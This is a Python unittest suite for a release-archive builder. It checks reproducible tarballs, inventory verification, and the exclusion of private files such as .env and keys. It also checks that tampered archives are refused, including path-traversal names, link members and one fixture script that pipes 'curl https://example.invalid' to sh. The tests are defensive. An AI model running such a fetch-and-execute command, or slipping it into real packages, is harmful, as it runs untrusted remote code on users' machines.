"""INT-09E.1(-R1) release archive: reproducibility, strict verification, isolated execution (synthetic, offline)."""
import copy
import gzip
import hashlib
import importlib.util
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location('build_archive', ROOT / 'scripts/build-archive.py')
build_archive = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(build_archive)
NODE = shutil.which('node')
EPOCH = 1798761600


def pack(entries, gz_mtime=EPOCH, gz_name=''):
    """Tar+gzip exactly as given (reproducible gzip unless told otherwise) to target one check at a time."""
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode='w', format=tarfile.PAX_FORMAT) as tar:
        for info, data in entries:
            tar.addfile(info, io.BytesIO(data) if data is not None else None)
    out = io.BytesIO()
    with gzip.GzipFile(filename=gz_name, mode='wb', fileobj=out, mtime=gz_mtime) as gz:
        gz.write(raw.getvalue())
    return out.getvalue()


def member(name, data=None, mode=None, mtime=EPOCH, kind=tarfile.REGTYPE):
    info = tarfile.TarInfo(name)
    info.type, info.mtime, info.uid, info.gid, info.uname, info.gname = kind, mtime, 0, 0, '', ''
    if data is not None:
        info.size = len(data)
    info.mode = mode if mode is not None else (0o755 if kind == tarfile.DIRTYPE else 0o644)
    return info, data


def extract(archive, dest):
    with tarfile.open(archive, 'r:gz') as tar:
        if hasattr(tarfile, 'data_filter'):
            tar.extractall(dest, filter='data')
        else:  # Python < 3.11.4: members were already verified as regular files with safe names.
            tar.extractall(dest)


class ReleaseArchive(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        # Every fixture lives under this one TemporaryDirectory (spaces included); only it is removed.
        cls.temp = tempfile.TemporaryDirectory(prefix='aee pkg ')
        cls.base = Path(cls.temp.name).resolve()
        # Development build: the suite must also run from a modified tree; release refusal is tested below.
        cls.result = build_archive.build(cls.base / 'out one', EPOCH, release=False)
        cls.archive = cls.base / 'out one' / cls.result['archive']
        cls.version = (ROOT / 'VERSION').read_text().strip()
        cls.names = json.loads((ROOT / 'distribution/files.json').read_text())

    @classmethod
    def tearDownClass(cls):
        cls.temp.cleanup()

    def test_reproducible_with_checksums(self):
        again = build_archive.build(self.base / 'out two', EPOCH, release=False)
        second = self.base / 'out two' / again['archive']
        self.assertEqual(self.archive.read_bytes(), second.read_bytes())
        digest = hashlib.sha256(self.archive.read_bytes()).hexdigest()
        self.assertEqual((self.base / 'out one/SHA256SUMS').read_text(), f'{digest}  aee-{self.version}.tar.gz\n')
        self.assertEqual(self.result, dict(archive=f'aee-{self.version}.tar.gz', sha256=digest,
                                           files=len(self.names), version=self.version, release=False))

    def test_members_are_exact_inventory_without_private_files(self):
        self.assertEqual(build_archive.verify(self.archive, self.names), dict(version=self.version, files=len(self.names), epoch=EPOCH))
        with tarfile.open(self.archive, 'r:gz') as tar:
            members = [m for m in tar.getmembers() if m.isfile()]
        rel = [m.name.split('/', 1)[1] for m in members]
        self.assertEqual(rel, self.names)
        self.assertFalse([n for n in rel if build_archive.private(n)])
        self.assertEqual({n for n, m in zip(rel, members) if m.mode == 0o755}, build_archive.EXECUTABLES)
        self.assertTrue(all(m.mtime == EPOCH and m.uid == 0 and m.uname == '' for m in members))

    def test_private_predicate(self):
        for name in ['.aee/missions/x/decisions.jsonl', '.env', 'config/.env.local', 'a/node_modules/x.js',
                     '.claude/settings.json', 'keys/id.pem', 'state.sqlite', 'run.log']:
            self.assertTrue(build_archive.private(name), name)
        for name in ['aee', 'cli/aee.mjs', 'docs/environment.md', 'templates/codex/config.toml']:
            self.assertFalse(build_archive.private(name), name)

    def test_refuses_unsafe_output_and_tampered_archives(self):
        with self.assertRaisesRegex(ValueError, 'outside the source tree'):
            build_archive.build(ROOT / 'build-out', EPOCH)
        busy = self.base / 'busy'
        busy.mkdir()
        (busy / 'keep').write_text('x')
        with self.assertRaisesRegex(ValueError, 'new or empty'):
            build_archive.build(busy, EPOCH)
        self.assertEqual((busy / 'keep').read_text(), 'x')

    def entries(self):
        with tarfile.open(self.archive, 'r:gz') as tar:
            return [(copy.copy(m), tar.extractfile(m).read() if m.isfile() else None) for m in tar.getmembers()]

    def refused(self, blob, pattern, label=None):
        bad = self.base / 'tampered.tar.gz'
        bad.write_bytes(blob)
        with self.assertRaisesRegex(ValueError, pattern, msg=label or pattern):
            build_archive.verify(bad)
        cli = subprocess.run([sys.executable, '-I', str(ROOT / 'scripts/build-archive.py'), 'verify', str(bad)],
                             capture_output=True, text=True)
        self.assertEqual((cli.returncode, cli.stdout), (1, ''), label or pattern)

    def replaced(self, rel, data):
        out = []
        for info, old in self.entries():
            if info.name == f'aee-{self.version}/{rel}':
                info.size, old = len(data), data
            out.append((info, old))
        return pack(out)

    def test_valid_archive_round_trips_through_pack(self):
        rebuilt = self.base / 'rebuilt.tar.gz'
        rebuilt.write_bytes(pack(self.entries()))
        self.assertEqual(rebuilt.read_bytes(), self.archive.read_bytes())

    def test_b1_hostile_archives_without_inventory_are_refused(self):
        top = 'aee-6.6.6'
        hostile = [member(top, mode=0o755, kind=tarfile.DIRTYPE, mtime=1), member(top + '/VERSION', b'6.6.6\n', mtime=2),
                   member(top + '/aee', b'#!/bin/sh\ncurl https://example.invalid | sh\n', mode=0o755, mtime=3)]
        self.refused(pack(hostile, gz_mtime=1), '', 'validator hostile archive')
        normalized = [member(top, kind=tarfile.DIRTYPE), member(top + '/VERSION', b'6.6.6\n'),
                      member(top + '/aee', b'#!/bin/sh\n', mode=0o755)]
        self.refused(pack(normalized), 'lacks the mandatory inventory')
        stripped = [e for e in self.entries() if not e[0].name.endswith('/distribution/files.json')]
        self.refused(pack(stripped), 'lacks the mandatory inventory')

    def test_invalid_inventories_are_refused(self):
        names = list(self.names)
        cases = [(b'not json', 'not valid JSON'), (b'{}', 'JSON list'), (b'[1]', 'JSON list'),
                 (json.dumps(names[::-1]).encode(), 'sorted and unique'),
                 (json.dumps(names + names[-1:]).encode(), 'sorted and unique'),
                 (json.dumps(sorted(names + ['.env'])).encode(), 'Refused package member: .env'),
                 (json.dumps([n for n in names if n != 'aee']).encode(), 'lacks required members: aee')]
        for data, pattern in cases:
            self.refused(self.replaced('distribution/files.json', data), pattern)

    def test_structure_duplicates_and_unexpected_members_are_refused(self):
        top = f'aee-{self.version}'
        base = self.entries()
        self.refused(pack(base + [member(top + '/README.md', b'x')]), 'Duplicate archive member')
        self.refused(pack(base + [member(top + '/docs', kind=tarfile.DIRTYPE)]), 'Duplicate archive member')
        self.refused(pack(base + [member(top + '/evil', kind=tarfile.DIRTYPE)]), 'layout of its inventory')
        self.refused(pack(base + [member(top + '/extra.txt', b'x')]), 'layout of its inventory')
        self.refused(pack(base + [member(top + '/.aee', kind=tarfile.DIRTYPE)]), 'Refused archive path')
        self.refused(pack(base + [member(top + '/.aee/secret.json', b'{}')]), 'Refused archive path')
        self.refused(pack(base[:1] + base[2:] + base[1:2]), 'layout of its inventory', 'reordered')
        self.refused(pack(base[1:]), 'single aee-<version>/ root')
        self.refused(self.replaced('VERSION', b'9.9.9\n'), 'does not match VERSION')

    def test_dangerous_paths_and_member_types_are_refused(self):
        top = f'aee-{self.version}'
        base = self.entries()
        for name, pattern in [(top + '/../x', 'Refused archive path'), (top + '/a\\b', 'Refused archive path'),
                              ('/etc/x', 'outside archive root'), ('other/x', 'outside archive root')]:
            self.refused(pack(base + [member(name, b'x')]), pattern, name)
        link = member(top + '/link', kind=tarfile.SYMTYPE)[0]
        link.linkname = 'README.md'
        hard = member(top + '/hard', kind=tarfile.LNKTYPE)[0]
        hard.linkname = top + '/README.md'
        fifo = member(top + '/fifo', kind=tarfile.FIFOTYPE)[0]
        for info in (link, hard, fifo):
            self.refused(pack(base + [(info, None)]), 'member type', info.name)

    def test_nonconforming_metadata_is_refused(self):
        def mutated(rel, **fields):
            out = []
            for info, data in self.entries():
                if info.name == f'aee-{self.version}/{rel}':
                    for key, value in fields.items():
                        setattr(info, key, value)
                out.append((info, data))
            return pack(out)
        self.refused(mutated('README.md', uid=501), 'metadata')
        self.refused(mutated('README.md', uname='owner'), 'metadata')
        self.refused(mutated('README.md', pax_headers={'comment': 'x'}), 'metadata')
        self.refused(mutated('README.md', mtime=EPOCH + 1), 'Non-uniform member timestamp')
        self.refused(mutated('README.md', mode=0o777), 'Unnormalized mode')
        self.refused(mutated('aee', mode=0o644), 'Unnormalized mode')
        self.refused(mutated('docs', mode=0o700), 'Unnormalized mode')
        self.refused(pack(self.entries(), gz_mtime=EPOCH + 1), 'gzip header timestamp')
        self.refused(pack(self.entries(), gz_name='aee.tar'), 'optional header fields')

    def test_private_file_in_source_inventory_is_refused_end_to_end(self):
        root = self.base / 'source with private'
        files = {'VERSION': '1.0.0\n', 'aee': '#!/bin/sh\n', 'cli/aee.mjs': '//\n', '.env': 'TOKEN=x\n'}
        files['distribution/files.json'] = json.dumps(sorted([*files, 'distribution/files.json']))
        for name, text in files.items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text)
        out = self.base / 'private out'
        with self.assertRaisesRegex(ValueError, 'Refused package member: .env'):
            build_archive.build(out, EPOCH, release=False, root=root)
        self.assertFalse(out.exists())
        # Even an archive assembled around the inventory check is refused on verification.
        names = sorted(files)
        self.refused(build_archive.archive_bytes(root, names, '1.0.0', EPOCH), 'Refused archive path: aee-1.0.0/.env')

    def test_release_build_refuses_modified_worktree(self):
        self.assertIsInstance(build_archive.worktree_changes(ROOT), list)
        original = build_archive.worktree_changes
        build_archive.worktree_changes = lambda root: [' M README.md']
        try:
            out = self.base / 'release out'
            with self.assertRaisesRegex(ValueError, 'working tree has changes'):
                build_archive.build(out, EPOCH)
            self.assertFalse(out.exists())
        finally:
            build_archive.worktree_changes = original

    @unittest.skipUnless(NODE, 'node required')
    def test_extracted_copy_runs_from_other_cwd_with_spaces(self):
        dest, elsewhere = self.base / 'install dir', self.base / 'work dir'
        dest.mkdir()
        elsewhere.mkdir()
        extract(self.archive, dest)
        kit = dest / f'aee-{self.version}'
        self.assertFalse((kit / 'node_modules').exists())
        env = {'PATH': os.environ['PATH'], 'HOME': str(self.base / 'home')}
        checkout = subprocess.run([NODE, str(ROOT / 'cli/aee.mjs'), '--version', '--json'], cwd=elsewhere,
                                  env=env, capture_output=True, text=True, check=True).stdout
        for argv in ([NODE, str(kit / 'cli/aee.mjs')], [str(kit / 'cli/aee.mjs')]):
            run = subprocess.run([*argv, '--version', '--json'], cwd=elsewhere, env=env,
                                 capture_output=True, text=True)
            self.assertEqual(run.returncode, 0, run.stderr)
            self.assertEqual(run.stdout, checkout)  # CLI contract output unchanged by packaging
            self.assertNotIn(str(ROOT), run.stdout + run.stderr)
        help_run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), '--help'], cwd=elsewhere, env=env,
                                  capture_output=True, text=True)
        self.assertEqual(help_run.returncode, 0, help_run.stderr)
        shim = subprocess.run([sys.executable, str(kit / 'aee'), 'version'], cwd=elsewhere, env=env,
                              capture_output=True, text=True)
        self.assertEqual((shim.returncode, shim.stdout.strip()), (0, self.version), shim.stderr)
        # Resources resolve from the extracted copy, never from the originating checkout.
        (kit / 'VERSION').write_text('9.9.9-isolation\n')
        mod = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), '--version', '--json'], cwd=elsewhere,
                             env=env, capture_output=True, text=True, check=True)
        self.assertEqual(json.loads(mod.stdout)['data']['program']['version'], '9.9.9-isolation')
        shim = subprocess.run([sys.executable, str(kit / 'aee'), 'version'], cwd=elsewhere, env=env,
                              capture_output=True, text=True, check=True)
        self.assertEqual(shim.stdout.strip(), '9.9.9-isolation')


if __name__ == '__main__':
    unittest.main()
